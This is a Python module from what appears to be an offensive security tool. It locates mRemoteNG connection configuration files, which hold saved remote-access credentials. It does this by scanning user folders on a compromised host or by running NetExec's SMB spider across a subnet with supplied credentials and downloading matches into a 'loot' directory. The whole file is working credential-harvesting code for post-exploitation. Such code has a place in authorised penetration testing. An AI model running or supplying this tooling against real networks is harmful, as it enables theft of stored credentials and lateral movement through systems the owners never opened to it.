"""Discovery: find mRemoteNG config files on hosts.

Two modes:
  * local : walk the local filesystem (post-exploitation on a single box).
  * remote: wrap NetExec (nxc) to sweep a subnet over SMB and download any
            confCons.xml / .backup / .settings it finds.

Remote discovery shells out to NetExec because its SMB spider handles auth,
share enumeration, and per-user AppData traversal. NetExec must be installed
and on PATH. The exact command is logged so it can be reproduced by hand.
"""

from __future__ import annotations

import shutil
import subprocess
from dataclasses import dataclass
from pathlib import Path

CONFIG_NAMES = ("confCons.xml", "confCons.backup", "mRemoteNG.settings")
# Substring NetExec's spider matches against remote paths.
DEFAULT_PATTERN = "confCons"
_NXC_CANDIDATES = ("nxc", "netexec", "crackmapexec", "cme")


@dataclass
class DiscoveryResult:
    files: list[Path]
    command: list[str] | None = None  # remote command that was run, if any
    stdout: str = ""
    returncode: int | None = None


def find_nxc() -> str | None:
    """Return the first NetExec-family binary found on PATH."""
    for name in _NXC_CANDIDATES:
        if shutil.which(name):
            return name
    return None


def local_scan(roots: list[str] | None = None) -> DiscoveryResult:
    """Recursively find mRemoteNG config files under the given roots.

    Defaults to C:\\Users when present, else the current user home. Symlinks
    are not followed to avoid loops.
    """
    if roots is None:
        default = Path("C:/Users")
        roots = [str(default)] if default.exists() else [str(Path.home())]

    found: list[Path] = []
    for root in roots:
        base = Path(root)
        if not base.exists():
            continue
        for name in CONFIG_NAMES:
            for hit in base.rglob(name):
                if hit.is_file():
                    found.append(hit)
    # De-duplicate while preserving order.
    seen: set[Path] = set()
    unique = [p for p in found if not (p in seen or seen.add(p))]
    return DiscoveryResult(files=unique)


def remote_spider(
    targets: str,
    username: str,
    password: str,
    domain: str | None = None,
    output_dir: str = "loot",
    pattern: str = DEFAULT_PATTERN,
    nxc_bin: str | None = None,
    extra_args: list[str] | None = None,
    timeout: int = 900,
) -> DiscoveryResult:
    """Sweep `targets` with NetExec's spider_plus module and download matches.

    `targets` is anything nxc accepts (CIDR, range, file, single host).
    Returns the downloaded files plus the exact command and raw output.
    """
    binary = nxc_bin or find_nxc()
    if binary is None:
        raise RuntimeError(
            "NetExec not found on PATH (looked for: "
            + ", ".join(_NXC_CANDIDATES)
            + "). Install netexec or pass --nxc-bin."
        )

    out_path = Path(output_dir)
    out_path.mkdir(parents=True, exist_ok=True)

    cmd = [binary, "smb", targets, "-u", username, "-p", password]
    if domain:
        cmd += ["-d", domain]
    cmd += [
        "-M", "spider_plus",
        "-o", "DOWNLOAD_FLAG=True",
        f"PATTERN={pattern}",
        f"OUTPUT_FOLDER={out_path}",
    ]
    if extra_args:
        cmd += extra_args

    proc = subprocess.run(
        cmd,
        capture_output=True,
        text=True,
        timeout=timeout,
        check=False,
    )

    downloaded = [
        p for name in CONFIG_NAMES for p in out_path.rglob(name) if p.is_file()
    ]
    return DiscoveryResult(
        files=downloaded,
        command=cmd,
        stdout=proc.stdout + proc.stderr,
        returncode=proc.returncode,
    )
